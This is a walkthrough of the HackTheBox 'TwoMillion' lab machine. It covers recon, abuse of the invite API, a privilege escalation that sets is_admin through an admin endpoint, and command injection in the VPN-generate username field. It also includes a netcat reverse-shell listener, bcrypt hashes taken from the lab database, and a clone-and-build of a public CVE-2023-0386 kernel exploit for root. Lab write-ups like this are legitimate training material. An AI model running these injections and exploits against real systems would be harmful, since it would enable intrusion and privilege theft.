Author: DIKID
Machine: Twomillion
Platform: HackTheBox
Difficulty: Easy
Area: Injections

## Search for open ports

After scanning with nmap, I found that ports 80 and 22 are open. I found a web application running on port 80, so I focused on three areas: **endpoints**, **Broken Access Control**, and **infrastructure CVEs**.

## Vulnerable endpoints (directories)

I found these directories with gobuster: 

```
/register             (Status: 200) [Size: 4527]
/login                (Status: 200) [Size: 3704]
/home                 (Status: 302) [Size: 0] [--> /]
/api                  (Status: 401) [Size: 0]
/logout               (Status: 302) [Size: 0] [--> /]
/404                  (Status: 200) Size: 1674
/0404                 (Status: 200) Size: 1674
/invite               (Status: 200) [Size: 3859]
```

After attempting to access the `/invite` directory, I found these API endpoints.

```
/api/v1/invite/verify
/api/v1/invite/how/to/generate
```

#### Broken Access Control on the website

I tested the login page with sqlmap and found no injectable parameters.

#### Subdomains 

I scanned the domain for subdomains, but was unsuccessful.

#### Search for CVE

I scanned the website with Nikto and Nuclei and identified the following CVE:

**CVE-2023-48795 — Terrapin (MITM attack):** identified via Nikto/Nuclei scanning. Unfortunately, I couldn’t exploit it within the HackTheBox environment.

#### Infrastructure overview

WAF: nginx-generic
Backend: PHP
Server: SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.1


## Exploitation

I tested the API endpoints and identified encrypted output. The response was encoded with ROT13, revealing instructions for generating an invite code.

```bash
curl -i -s -X POST 'http://2million.htb/api/v1/invite/how/to/generate' \
  -H 'X-Requested-With: XMLHttpRequest'
```
```json
{"0":200,"success":1,"data":{"data":"Va beqre gb trarengr gur vaivgr pbqr, znxr n CBFG erdhrfg gb \/ncv\/i1\/vaivgr\/trarengr","enctype":"ROT13"},"hint":"Data is encrypted ... We should probably check the encryption type in order to decrypt it..."}
```

I decrypted the output and discovered the new API endpoint **/api/v1/invite/generate**. Then I generated the invite code.

```bash
 curl -i -s -X POST 'http://2million.htb/api/v1/invite/generate' \
  -H 'X-Requested-With: XMLHttpRequest'

{"0":200,"success":1,"data":{"code":"UlpGTVAtNlM2V1QtQzJBM0wtTFo5S0k=","format":"encoded"}}
```

Decoded from base64 → **RZFMP-XXXX-XXXX-XXXX**

Using the invite key, I gained access to the website. I navigated to the `/api/v1` root endpoint and found a list of available routes.

```json

{
  "/api/v1": "Route List",
  "/api/v1/invite/how/to/generate": "Instructions on invite code generation",
  "/api/v1/invite/generate": "Generate invite code",
  "/api/v1/invite/verify": "Verify invite code",
  "/api/v1/user/auth": "Check if user is authenticated",
  "/api/v1/user/vpn/generate": "Generate a new VPN configuration",
  "/api/v1/user/vpn/regenerate": "Regenerate VPN configuration",
  "/api/v1/user/vpn/download": "Download OVPN file",
  "/api/v1/user/register": "Register a new user",
  "/api/v1/user/login": "Login with existing user",
  "/api/v1/admin/auth": "Check if user is admin",
  "/api/v1/admin/vpn/generate": "Generate VPN for specific user",
  "/api/v1/admin/settings/update": "Update user settings"
}
```

I identified an API endpoint that enabled me to escalate privileges and obtain administrator rights.

```bash
curl -i -s -X PUT \
  -H "Content-Type: application/json" \
  -H "X-Requested-With: XMLHttpRequest" \
  -H "Cookie: PHPSESSID=<REDACTED>" \
  -d '{"username":"ivan","email":"ivan@test.com","is_admin":1}' \
  'http://2million.htb/api/v1/admin/settings/update'
  
HTTP/1.1 200 OK
Server: nginx
Date: Sun, 26 Oct 2025 14:42:22 GMT
Content-Type: application/json
Transfer-Encoding: chunked
Connection: keep-alive
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache

{"id":15,"username":"ivan","is_admin":1}

┌──(root㉿WIN-C5VT70U7321)-[/home/ivan]
└─# curl -i -s -X GET \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Accept: application/json' \
  -H 'Cookie: PHPSESSID=<REDACTED>' \
  'http://2million.htb/api/v1/user/auth'
              
HTTP/1.1 200 OK
Server: nginx
Date: Sun, 26 Oct 2025 14:42:35 GMT
Content-Type: application/json
Transfer-Encoding: chunked
Connection: keep-alive
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache

{"loggedin":true,"username":"ivan","is_admin":1}
```

### RCE

I targeted the `/api/v1/admin/vpn/generate` endpoint to attempt remote command execution. By injecting into the `username` parameter, I confirmed command execution:

```bash
curl -s \
  -H "Content-Type: application/json" \
  -H "X-Requested-With: XMLHttpRequest" \
  -H "Cookie: PHPSESSID=<REDACTED>" \
  -d '{"username":"test; id; echo MARKER; #"}' \
  "http://2million.htb/api/v1/admin/vpn/generate" | grep -E "uid|MARKER"
  
uid=33(www-data) gid=33(www-data) groups=33(www-data)
MARKER
```

The response included `uid=33(www-data)` and the string `MARKER`, confirming RCE. I then started a netcat listener (`nc -lvnp 4444`) and obtained a reverse shell by sending a payload that spawns an interactive shell.


After gaining a shell as `www-data`, I enumerated the web directory `/var/www/html` and found a `.env` file containing database credentials. The database contained bcrypt hashes:


```text
$2y$10$TG6oZ3ow5UZhLlw7MDME5um7j/7Cw1o6BhY8RhHMnrr2ObU3loEMq
$2y$10$wATidKUukcOeJRaBpYtOyekSpwkKghaNYr5pjsomZUKAd0wbzw4QK
```


I attempted to crack the bcrypt hashes using hashcat with the rockyou.txt dictionary, but was unsuccessful. I then tried using the discovered credentials for SSH authentication; this worked and I obtained the user flag.

### LPE

During local enumeration, I found that the kernel version `5.15.70-051570-generic` was vulnerable to CVE-2023-0386, which I used to escalate privileges to root.

```bash
# Preparing the files
git clone https://github.com/sxlmnwb/CVE-2023-0386 && cd CVE-2023-0386
make all

# Exploit (terminal 1)
./fuse ./ovlcap/lower ./gc

# Exploit (terminal 2)
./exp
```

Finally, in the second terminal, I obtained a root shell and captured the flag.
